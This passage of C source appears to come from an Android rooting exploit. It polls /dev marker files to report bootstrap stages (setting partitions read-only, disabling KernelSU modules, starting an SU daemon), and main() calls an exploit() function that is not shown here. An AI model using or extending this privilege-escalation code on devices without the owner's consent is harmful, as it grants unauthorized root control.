        { "/dev/dfm3",  "bootstrap: setting partitions ro",                 -1 },
        { "/dev/dfmw1", "bootstrap: WARNING - set partitions ro failed",    -1 },
        { "/dev/dfm4",  "bootstrap: disabling ksu modules",                 -1 },
        { "/dev/dfme1", "bootstrap: ERROR - disable modules failed",         1 },
        { "/dev/dfm5",  "bootstrap: starting SU daemon",                    -1 },
        { "/dev/dfm6",  "ksud start: SUCCESS",                               0 },
        { "/dev/dfme2", "ksud start: ERROR - ksud nonzero exit",             1 },
    };
    int seen[sizeof(markers)/sizeof(markers[0])] = {0};

    for (int elapsed = 0; elapsed < 10000; elapsed += 10) {
        usleep(10000);
        for (size_t j = 0; j < sizeof(markers)/sizeof(markers[0]); j++) {
            if (!seen[j] && access(markers[j].path, F_OK) == 0) {
                seen[j] = 1;
                printf("%s\n", markers[j].msg);
                if (markers[j].rc >= 0) { rc = markers[j].rc; goto done; }
            }
        }
    }
    printf("timeout: ERROR - check logcat & dmesg\n");
done:
    if (rc == 3) printf("patch: ERROR - failed to patch files\n");
    return rc;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (setup(argc, argv) != 0) return 2;
    int rc = exploit();
    cleanup();
    return rc;
}
